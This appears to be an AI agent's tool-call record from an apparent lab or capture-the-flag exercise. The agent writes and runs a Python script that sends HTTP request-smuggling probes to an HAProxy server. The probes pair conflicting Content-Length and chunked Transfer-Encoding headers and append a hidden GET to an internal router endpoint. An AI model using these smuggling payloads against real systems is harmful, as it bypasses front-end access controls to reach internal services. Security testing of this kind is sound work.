# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","accepted-exit-codes":"0","directly_call_reason":"用不同 CL 与固定 chunked 终止符对 haproxy 做有区分力的实验，确定其 CL/TE 优先级","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/probe5.py \u003c\u003c'PY'\nimport socket,time\nip='172.18.0.5'\ndef send(name,cl,body,wait=2.0):\n    print('='*12,name,'='*12)\n    req=('POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32974\\r\\nContent-Length: %d\\r\\nTransfer-Encoding: chunked\\r\\nConnection: keep-alive\\r\\n\\r\\n'%cl)+body\n    s=socket.create_connection((ip,8001),timeout=5); s.settimeout(wait)\n    s.sendall(req.encode())\n    out=b'';t0=time.time()\n    try:\n        while time.time()-t0\u003cwait+0.5:\n            b=s.recv(65535)\n            if not b: break\n            out+=b\n    except socket.timeout: pass\n    s.close()\n    t=out.decode('latin1')\n    print(t[:700].replace('\\r\\n','\\n'))\n    print('\u003e\u003e\u003e statuses:', [l for l in t.split('\\r\\n') if l.startswith('HTTP/')])\n\nsm='GET /devices/cpu_arm/status HTTP/1.1\\r\\nHost: internal.router\\r\\n\\r\\n'\nsend('CL4_chunkterm_then_get', 4, '0\\r\\n\\r\\n'+sm)\nsend('CL5_chunkterm_then_get', 5, '0\\r\\n\\r\\n'+sm)\nsend('CL6_chunkterm_then_get', 6, '0\\r\\n\\r\\n'+sm)\nsend('CL0_chunkless_then_get', 0, sm)\nPY\npython3 /tmp/probe5.py","timeout":60},"identifier":"haproxy_cl_te_decisive"}
```

